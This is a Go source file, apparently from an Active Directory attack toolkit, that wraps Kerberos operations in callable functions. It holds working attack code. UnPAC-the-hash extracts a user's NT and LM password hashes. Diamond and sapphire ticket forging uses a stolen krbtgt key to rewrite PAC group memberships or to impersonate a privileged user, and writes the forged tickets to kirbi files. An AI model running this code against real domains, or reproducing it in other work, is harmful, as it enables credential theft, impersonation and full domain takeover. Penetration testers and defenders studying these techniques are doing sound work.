package kerberos

import (
	"encoding/hex"
	"fmt"
	"net"
	"os"
	"strings"

	"github.com/Ganron007/AD-IOE/internal/core/fsutil"
	mkerberos "github.com/TheManticoreProject/Manticore/network/kerberos/v5"
	"github.com/TheManticoreProject/Manticore/network/kerberos/v5/messages"
)

// U2UTicket requests a user-to-user ticket for targetUser using the supplied
// target TGT file and writes the raw service ticket to outPath.
func U2UTicket(opts ClientOptions, targetUser, targetRealm, targetTGTPath, outPath string) (string, error) {
	if strings.TrimSpace(targetUser) == "" || strings.TrimSpace(targetTGTPath) == "" || strings.TrimSpace(outPath) == "" {
		return "", fmt.Errorf("kerberos: target user, target TGT file and output path are required")
	}
	targetTGT, err := os.ReadFile(targetTGTPath)
	if err != nil {
		return "", fmt.Errorf("kerberos: read target TGT: %w", err)
	}
	kc, err := buildClient(opts)
	if err != nil {
		return "", err
	}
	if err := ensureTGT(kc); err != nil {
		return "", err
	}
	_, raw, _, _, err := kc.GetTGSU2U(targetUser, targetRealm, targetTGT)
	if err != nil {
		return "", fmt.Errorf("kerberos: U2U: %w", err)
	}
	if err := fsutil.WriteFileAtomic0600(outPath, raw); err != nil {
		return "", fmt.Errorf("kerberos: write U2U ticket: %w", err)
	}
	return fmt.Sprintf("U2U ticket for %s written to %s", targetUser, outPath), nil
}

// ForwardedTGT requests a forwarded TGT for the supplied addresses and writes
// the raw ticket to outPath.
func ForwardedTGT(opts ClientOptions, addressList []string, outPath string) (string, error) {
	if strings.TrimSpace(outPath) == "" {
		return "", fmt.Errorf("kerberos: output path is required")
	}
	addresses, err := parseHostAddresses(addressList)
	if err != nil {
		return "", err
	}
	kc, err := buildClient(opts)
	if err != nil {
		return "", err
	}
	if err := ensureTGT(kc); err != nil {
		return "", err
	}
	_, raw, _, _, err := kc.GetForwardedTGT(addresses)
	if err != nil {
		return "", fmt.Errorf("kerberos: forwarded TGT: %w", err)
	}
	if err := fsutil.WriteFileAtomic0600(outPath, raw); err != nil {
		return "", fmt.Errorf("kerberos: write forwarded TGT: %w", err)
	}
	return fmt.Sprintf("forwarded TGT written to %s", outPath), nil
}

// ProxyTicket requests a proxy service ticket for spn and writes the raw ticket
// to outPath.
func ProxyTicket(opts ClientOptions, spn string, addressList []string, outPath string) (string, error) {
	if strings.TrimSpace(spn) == "" || strings.TrimSpace(outPath) == "" {
		return "", fmt.Errorf("kerberos: SPN and output path are required")
	}
	addresses, err := parseHostAddresses(addressList)
	if err != nil {
		return "", err
	}
	kc, err := buildClient(opts)
	if err != nil {
		return "", err
	}
	if err := ensureTGT(kc); err != nil {
		return "", err
	}
	_, raw, _, _, err := kc.GetProxyTicket(spn, addresses)
	if err != nil {
		return "", fmt.Errorf("kerberos: proxy ticket: %w", err)
	}
	if err := fsutil.WriteFileAtomic0600(outPath, raw); err != nil {
		return "", fmt.Errorf("kerberos: write proxy ticket: %w", err)
	}
	return fmt.Sprintf("proxy ticket for %s written to %s", spn, outPath), nil
}

// UnPAC obtains/uses a TGT and runs UnPAC-the-hash, returning formatted LM/NT
// hashes. The caller must treat the result as secret.
func UnPAC(opts ClientOptions) (string, error) {
	kc, err := buildClient(opts)
	if err != nil {
		return "", err
	}
	if err := ensureTGT(kc); err != nil {
		return "", err
	}
	lm, nt, err := kc.UnPACTheHash()
	if err != nil {
		return "", fmt.Errorf("kerberos: UnPAC-the-hash: %w", err)
	}
	return fmt.Sprintf("lm_hash: %x\nnt_hash: %x", lm, nt), nil
}

// DiamondModifications describes PAC edits applied to a genuine TGT.
type DiamondModifications struct {
	AddGroupRIDs    []uint32
	ExtraSIDs       []string
	UserRID         uint32
	PrimaryGroupRID uint32
}

// ForgeDiamondTicket obtains a genuine TGT, modifies its PAC with the krbtgt
// key, and writes the resulting kirbi.
func ForgeDiamondTicket(opts ClientOptions, keyHex string, mods DiamondModifications, outKirbi string) (string, error) {
	key, etype, err := decodeForgingKey(keyHex)
	if err != nil {
		return "", err
	}
	if strings.TrimSpace(outKirbi) == "" {
		return "", fmt.Errorf("kerberos: output kirbi path is required")
	}
	kc, err := buildClient(opts)
	if err != nil {
		return "", err
	}
	if err := ensureTGT(kc); err != nil {
		return "", err
	}
	_ = etype // diamond takes the TGT enc-part etype
	forged, err := kc.ForgeDiamond(key, mkerberos.PACModifications{
		AddGroupRIDs: mods.AddGroupRIDs, ExtraSIDs: mods.ExtraSIDs,
		UserRID: mods.UserRID, PrimaryGroupRID: mods.PrimaryGroupRID,
	})
	if err != nil {
		return "", fmt.Errorf("kerberos: forge diamond: %w", err)
	}
	return writeForgedKirbi(forged, outKirbi, "diamond")
}

// ForgeSapphireTicket harvests a privileged user's genuine PAC via S4U2Self+U2U,
// grafts it into a TGT signed with the krbtgt key, and writes the kirbi.
func ForgeSapphireTicket(opts ClientOptions, keyHex string, keyEType int, impersonateUser, outKirbi string) (string, error) {
	key, inferredEType, err := decodeForgingKey(keyHex)
	if err != nil {
		return "", err
	}
	if keyEType == 0 {
		keyEType = inferredEType
	}
	if strings.TrimSpace(impersonateUser) == "" || strings.TrimSpace(outKirbi) == "" {
		return "", fmt.Errorf("kerberos: impersonated user and output kirbi path are required")
	}
	kc, err := buildClient(opts)
	if err != nil {
		return "", err
	}
	if err := ensureTGT(kc); err != nil {
		return "", err
	}
	forged, err := kc.ForgeSapphire(mkerberos.SapphireOptions{
		ImpersonateUser: impersonateUser, Key: key, KeyEType: keyEType,
	})
	if err != nil {
		return "", fmt.Errorf("kerberos: forge sapphire: %w", err)
	}
	return writeForgedKirbi(forged, outKirbi, "sapphire")
}

func writeForgedKirbi(forged *mkerberos.ForgedTicket, path, kind string) (string, error) {
	blob, err := forged.KirbiBytes()
	if err != nil {
		return "", fmt.Errorf("kerberos: serialize %s kirbi: %w", kind, err)
	}
	if err := fsutil.WriteFileAtomic0600(path, blob); err != nil {
		return "", fmt.Errorf("kerberos: write %s kirbi: %w", kind, err)
	}
	return fmt.Sprintf("%s ticket forged and written to %s", kind, path), nil
}

func decodeForgingKey(keyHex string) ([]byte, int, error) {
	keyHex = strings.TrimSpace(keyHex)
	if i := strings.LastIndex(keyHex, ":"); i >= 0 {
		keyHex = strings.TrimSpace(keyHex[i+1:])
	}
	key, err := hex.DecodeString(keyHex)
	if err != nil || len(key) == 0 {
		return nil, 0, fmt.Errorf("kerberos: invalid key hex")
	}
	etype := 0
	switch len(key) {
	case 16:
		etype = 23
	case 32:
		etype = 18
	}
	return key, etype, nil
}

func parseHostAddresses(values []string) ([]messages.HostAddress, error) {
	out := make([]messages.HostAddress, 0, len(values))
	for _, value := range values {
		value = strings.TrimSpace(value)
		if value == "" {
			continue
		}
		ip := net.ParseIP(value)
		if ip == nil {
			return nil, fmt.Errorf("kerberos: invalid address %q", value)
		}
		if v4 := ip.To4(); v4 != nil {
			out = append(out, messages.HostAddress{AddrType: 2, Address: v4})
		} else {
			out = append(out, messages.HostAddress{AddrType: 24, Address: ip.To16()})
		}
	}
	return out, nil
}
